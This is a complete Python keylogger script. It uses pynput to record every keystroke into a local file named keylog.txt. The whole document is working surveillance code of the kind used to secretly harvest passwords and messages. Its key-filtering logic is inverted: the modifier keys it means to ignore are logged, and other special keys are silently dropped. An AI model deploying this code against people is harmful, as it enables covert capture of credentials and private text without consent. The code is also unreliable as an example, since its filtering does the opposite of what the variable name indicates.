from pynput import keyboard

ignorar_teclas = {
    keyboard.Key.shift,
    keyboard.Key.shift_r,
    keyboard.Key.ctrl_l,
    keyboard.Key.ctrl_r,
    keyboard.Key.alt_l,
    keyboard.Key.alt_r,
    keyboard.Key.caps_lock,
    keyboard.Key.cmd,
}

def on_press(tecla):
    try:
        with open("keylog.txt", "a") as f:
            f.write(tecla.char)
    except AttributeError:
        with open("keylog.txt", "a") as f:
            if tecla == keyboard.Key.space:
                f.write(" ")
            elif tecla == keyboard.Key.enter:
                f.write("\n")
            elif tecla == keyboard.Key.tab:
                f.write("\t")
            elif tecla == keyboard.Key.backspace:
                f.write("[BACKSPACE]")
            elif tecla == keyboard.Key.esc:
                f.write("[ESC]")
            elif tecla not in ignorar_teclas:
                pass
            else:
                f.write(f"[{tecla}]")
with keyboard.Listener(on_press=on_press) as listener:
    listener.join()